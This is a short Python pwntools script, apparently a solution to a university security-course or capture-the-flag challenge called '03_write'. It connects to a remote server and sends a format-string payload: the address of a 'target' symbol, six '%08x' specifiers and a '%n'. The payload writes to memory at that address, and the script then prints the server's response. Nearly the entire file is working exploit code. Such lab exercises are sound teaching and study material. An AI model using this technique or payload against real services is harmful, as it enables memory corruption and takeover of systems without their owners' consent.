from urllib import response
from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25193

s = remote(SERVER, PORT, timeout=9999)

elf = ELF("03_write")
target_address = elf.symbols["target"]

payload = p32(target_address) 
payload += b"%08x" * 6 + b"%n" # %08x%08x%08x%08x%08x%08x%n 
s.sendline(payload)

s.recvline() # skip prints
s.recvline()

r = s.recvline() 
print(r.decode())